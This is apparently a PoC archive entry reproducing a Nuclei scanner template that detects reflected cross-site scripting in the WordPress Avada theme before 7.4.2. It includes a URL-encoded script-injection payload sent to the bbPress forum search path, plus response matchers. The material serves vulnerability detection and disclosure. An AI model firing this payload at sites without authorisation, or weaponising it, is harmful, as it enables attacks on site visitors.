---
title: 'avada-xss: WordPress Avada Website Builder <7.4.2 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Avada Website Builder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avada-xss.yaml
biupoc_url: https://poc.biu.life/ti/Myoy0gra80Bz_4TpQAl9AwMBilz3DZMb25QRfYS734GMgqdPSQjtaWWgvIvBc9AVsCCasj4NpofIIXRWsFBkqKY5uJPS4lVhNDkpGqpiWbrqp2SfDVB3PayrYw
references:
- https://wpscan.com/vulnerability/eb172b07-56ab-41ce-92a1-be38bab567cb/
- https://malcure.com/blog/news/avada-wordpress-theme-7-4-2-reflected-cross-site-scripting/
- https://avada.com/blog/version-7-4-2-security-update/
- https://wpscan.com/vulnerability/8a05ff50-ed05-402f-a1c9-b611dff80d76/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/Avada/avada-741-stored-cross-site-scripting
- https://github.com/projectdiscovery/nuclei-templates/issues/4214
- https://sploitus.com/exploit?id=WPEX-ID:EB172B07-56AB-41CE-92A1-BE38BAB567CB
---

# avada-xss: WordPress Avada Website Builder <7.4.2 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Myoy0gra80Bz_4TpQAl9AwMBilz3DZMb25QRfYS734GMgqdPSQjtaWWgvIvBc9AVsCCasj4NpofIIXRWsFBkqKY5uJPS4lVhNDkpGqpiWbrqp2SfDVB3PayrYw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Avada Website Builder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Avada Website Builder prior to 7.4.2 contains a cross-site scripting vulnerability. The theme does not properly escape bbPress searches before outputting them back as breadcrumbs.

## PoC

```yaml
id: avada-xss

info:
  name: WordPress Avada Website Builder <7.4.2 - Cross-Site Scripting
  author: Akincibor
  severity: high
  description: WordPress Avada Website Builder prior to 7.4.2 contains a cross-site scripting vulnerability. The theme does not properly escape bbPress searches before outputting them back as breadcrumbs.
  reference:
    - https://wpscan.com/vulnerability/eb172b07-56ab-41ce-92a1-be38bab567cb
    - https://theme-fusion.com/documentation/avada/installation-maintenance/avada-changelog/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,wp,wordpress,wp-theme,avada,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/forums/search/z-->%22%3e%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E/'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"></script><script>alert(document.domain)</script>'
          - 'avada-footer-scripts'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402201c433858949438bc813d185dc3e1a23863781206ebede1c6e6456199ff4af30602207b88d65fb81e0aef8f509d0981ef0e79aedcf00d0f8489f76a73afa20b961f95:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avada-xss-wordpress-avada-website-builder-7-4-2-cross-site-scripting.yaml`](../../pocs/2025/2025_avada-xss-wordpress-avada-website-builder-7-4-2-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avada-xss.yaml
- https://wpscan.com/vulnerability/eb172b07-56ab-41ce-92a1-be38bab567cb/
- https://malcure.com/blog/news/avada-wordpress-theme-7-4-2-reflected-cross-site-scripting/
- https://avada.com/blog/version-7-4-2-security-update/
- https://wpscan.com/vulnerability/8a05ff50-ed05-402f-a1c9-b611dff80d76/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/Avada/avada-741-stored-cross-site-scripting
- https://github.com/projectdiscovery/nuclei-templates/issues/4214
- https://sploitus.com/exploit?id=WPEX-ID:EB172B07-56AB-41CE-92A1-BE38BAB567CB
